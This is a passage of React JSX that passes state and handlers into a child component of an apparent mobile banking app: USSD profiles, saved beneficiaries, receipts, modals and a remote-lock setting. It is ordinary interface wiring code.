          walletUssdProfiles={walletUssdProfiles}
          activeWalletUssdId={activeWalletUssdId}
          setActiveWalletUssdId={setActiveWalletUssdId}
          bankUssdProfiles={bankUssdProfiles}
          activeBankUssdId={activeBankUssdId}
          setActiveBankUssdId={setActiveBankUssdId}
          bankCustomUssdMap={bankCustomUssdMap}
          onSaveBankCustomUssd={(bankId, tpl) => {
            setBankCustomUssdMap((prev) => {
              const next = { ...prev };
              if (!tpl) delete next[bankId];
              else next[bankId] = tpl;
              return next;
            });
          }}
          showBeneficiariesModal={showBeneficiariesModal}
          setShowBeneficiariesModal={setShowBeneficiariesModal}
          savedReceivers={savedReceivers}
          onSelectSavedReceiver={(r) => {
            setRecipientAcc(r.accountNumber);
            setRecipientName(r.accountName);
            setAccountChecked(true);
            if (r.bankId && r.bankId !== 'dashen') {
              setChannel('other_banks');
              const matched = DASHEN_BANKS.find((b) => b.id === r.bankId);
              if (matched) setSelectedBank(matched);
            } else {
              setChannel('dashen');
              setSelectedBank(DASHEN_BANKS[5]);
            }
            setShowBeneficiariesModal(false);
            setScreen('enterAmount');
          }}
          onDeleteSavedReceiver={(id) =>
            setSavedReceivers((prev) => prev.filter((r) => r.id !== id))
          }
          showCardsModal={showCardsModal}
          setShowCardsModal={setShowCardsModal}
          showRequestMoneyModal={showRequestMoneyModal}
          setShowRequestMoneyModal={setShowRequestMoneyModal}
          onToast={showToast}
          officialReceiptData={officialReceiptData}
          onCloseOfficialReceipt={() => setOfficialReceiptData(null)}
          showOwnerDashboard={showOwnerDashboard}
          onCloseOwnerDashboard={() => setShowOwnerDashboard(false)}
          onRemoteLockChange={(locked, reasonMsg) =>
            setRemoteLockState({ locked, message: reasonMsg })
          }
          showMessagesModal={showMessagesModal}
          onCloseMessagesModal={() => setShowMessagesModal(false)}
          showSupportStoreModal={showSupportStoreModal}
          onCloseSupportStoreModal={() => setShowSupportStoreModal(false)}
          selectedBank={selectedBank}
          transactions={transactions}
        />
      </div>
    </div>
  );
}
